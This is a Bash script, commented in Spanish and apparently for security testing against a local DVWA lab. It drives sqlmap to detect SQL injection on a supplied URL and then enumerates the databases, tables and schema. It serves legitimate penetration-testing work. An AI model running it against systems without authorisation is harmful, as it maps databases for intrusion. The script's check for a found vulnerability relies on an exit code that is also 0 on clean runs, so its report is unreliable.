#!/bin/bash

# Script para testing de SQL Injection con sqlmap
# Uso: ./sql-injection-test.sh <target_url>

if [ $# -eq 0 ]; then
    echo "Uso: $0 <target_url>"
    echo "Ejemplo: $0 'http://localhost:8081/vulnerabilities/sqli/?id=1&Submit=Submit#'"
    exit 1
fi

TARGET=$1
RESULTS_DIR="/home/security/results/sqli_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$RESULTS_DIR"

echo "💉 Iniciando test de SQL Injection en: $TARGET"
echo "📁 Resultados en: $RESULTS_DIR"

# Test básico de SQL injection
echo "🔍 Ejecutando detección básica..."
sqlmap -u "$TARGET" \
    --batch \
    --level=1 \
    --risk=1 \
    --output-dir="$RESULTS_DIR" \
    --text-only \
    2>/dev/null

# Si encuentra vulnerabilidades, ejecutar tests más profundos
if [ $? -eq 0 ]; then
    echo "✅ Vulnerabilidad detectada, ejecutando tests avanzados..."
    
    # Enumerar bases de datos
    echo "🗃️  Enumerando bases de datos..."
    sqlmap -u "$TARGET" \
        --batch \
        --dbs \
        --output-dir="$RESULTS_DIR" \
        2>/dev/null
    
    # Enumerar tablas de la base actual
    echo "📊 Enumerando tablas..."
    sqlmap -u "$TARGET" \
        --batch \
        --current-db \
        --tables \
        --output-dir="$RESULTS_DIR" \
        2>/dev/null
    
    # Intentar obtener esquema
    echo "🏗️  Obteniendo esquema..."
    sqlmap -u "$TARGET" \
        --batch \
        --schema \
        --output-dir="$RESULTS_DIR" \
        2>/dev/null
        
else
    echo "❌ No se detectaron vulnerabilidades SQL"
fi

echo "✅ Test de SQL Injection completado"
echo "📋 Revisa los resultados en: $RESULTS_DIR"
ls -la "$RESULTS_DIR"